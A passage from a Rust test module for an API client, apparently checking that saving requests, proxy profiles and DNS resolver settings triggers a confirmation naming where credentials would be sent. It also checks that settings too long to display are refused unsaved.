        assert_eq!(f.app.request(&shop.meta.id).unwrap().spec.url, "https://shop.example/x", "nothing was saved");

        // With "Staging" active it leads, and the destination with no
        // environment is still listed.
        make_active(&f.app, f.ws, staging.meta.id);
        let yes = Answer::yes();
        create_request(&f.st, &yes, f.ws, None, "x".into(), spec).await.unwrap();
        let asked = yes.asked.lock()[0].clone();
        let staging_first = "Destinations (2):\n• https://other.example:443 (sent with “Staging”)\n• https://api.example:443 (sent with no environment)\n\n";
        assert!(asked.starts_with(staging_first), "{asked}");
        save_request(&f.st, &yes, moved).await.unwrap();
        assert_eq!(yes.times(), 2);
        let asked = yes.asked.lock()[1].clone();
        assert!(asked.starts_with(staging_first), "{asked}");
    }

    /// A workspace save that points its requests at a custom DNS resolver is
    /// asked with the resolver's servers on their own line, not in the line
    /// for other connection settings; a proxy's address is named whole,
    /// however long.
    #[tokio::test]
    async fn a_custom_resolver_and_a_long_proxy_address_are_named() {
        use anvil_domain::settings::ResolverMode;
        let f = fixture();
        let proxy = f.app.save_proxy_profile(proxy_profile(f.ws, "Corp Proxy", "127.0.0.1:8080")).unwrap();
        let mut spec = RequestSpec::http("GET", "http://billing.internal/x");
        spec.auth = bearer(&f.secret);
        spec.settings.proxy_profile_id = Some(ProxySelection::Profile { id: proxy.id });
        f.app.create_request(&f.ws, None, "B", spec).unwrap();

        let mut ws = f.app.workspace(&f.ws).unwrap();
        ws.settings.resolver = Some(ResolverMode::Custom { nameservers: vec!["192.0.2.53:53".into()] });
        let no = Answer::no();
        assert_eq!(save_workspace(&f.st, &no, ws).await, Err(NOT_CONFIRMED.to_string()));
        assert_eq!(no.times(), 1);
        let asked = no.asked.lock()[0].clone();
        assert!(asked.contains("\n• DNS resolver: the DNS servers 192.0.2.53:53 (saved: the system resolver)\n"), "{asked}");
        assert!(!asked.contains("Other connection settings"), "{asked}");
        assert_eq!(f.app.workspace(&f.ws).unwrap().settings.resolver, None, "nothing was saved");

        let long = format!("corp-proxy.example.com.{}.other.example:8080", "x".repeat(60));
        let mut moved = proxy.clone();
        moved.address = long.clone();
        let no = Answer::no();
        assert_eq!(save_proxy_profile(&f.st, &no, moved).await, Err(NOT_CONFIRMED.to_string()));
        assert_eq!(no.times(), 1);
        let asked = no.asked.lock()[0].clone();
        assert!(asked.contains(&format!("(HTTP proxy {long}) (saved: “Corp Proxy” #")), "{asked}");
        assert_eq!(f.app.proxy_profiles(&f.ws).unwrap()[0].address, "127.0.0.1:8080", "nothing was saved");
    }

    /// A proxy address, DNS override or custom resolver past the limit the
    /// confirmation shows is refused at the confirmation, which could not
    /// show it whole: nothing is asked or saved, and the refusal names the
    /// setting and the bounds.
    #[tokio::test]
    async fn a_connection_setting_past_the_shown_limit_is_refused() {
        use anvil_domain::settings::ResolverMode;
        let f = fixture();
        let proxy = f.app.save_proxy_profile(proxy_profile(f.ws, "Corp Proxy", "127.0.0.1:8080")).unwrap();
        let mut spec = RequestSpec::http("GET", "http://billing.internal/x");
        spec.auth = bearer(&f.secret);
        spec.settings.proxy_profile_id = Some(ProxySelection::Profile { id: proxy.id });
        f.app.create_request(&f.ws, None, "B", spec).unwrap();

        let mut moved = proxy.clone();
        moved.address = format!("{}.example:8080", "x".repeat(250));
        let no = Answer::no();
        let refused = save_proxy_profile(&f.st, &no, moved).await.unwrap_err();
        assert!(refused.contains("past the limit the confirmation shows, the address of the proxy “Corp Proxy”"), "{refused}");
        assert!(refused.contains("nothing was changed") && refused.contains("a proxy address of at most 261"), "{refused}");
        assert_eq!(f.app.proxy_profiles(&f.ws).unwrap()[0].address, "127.0.0.1:8080", "nothing was saved");

        let mut ws = f.app.workspace(&f.ws).unwrap();
        ws.settings.dns_overrides.push(DnsOverride { host: format!("{}.internal", "x".repeat(250)), addresses: vec!["127.0.0.1".into()] });
        let refused = save_workspace(&f.st, &no, ws.clone()).await.unwrap_err();
        assert!(refused.contains("past the limit the confirmation shows, the DNS override for “"), "{refused}");
        ws.settings.dns_overrides.clear();
        ws.settings.resolver = Some(ResolverMode::Custom { nameservers: vec![String::from("192.0.2.53:53"); 17] });
        let refused = save_workspace(&f.st, &no, ws).await.unwrap_err();
        assert!(refused.contains("past the limit the confirmation shows, the servers of the custom DNS resolver"), "{refused}");
        assert_eq!(no.times(), 0, "nothing was asked");
        let saved = f.app.workspace(&f.ws).unwrap();
        assert!(saved.settings.dns_overrides.is_empty() && saved.settings.resolver.is_none(), "nothing was saved");
    }
}
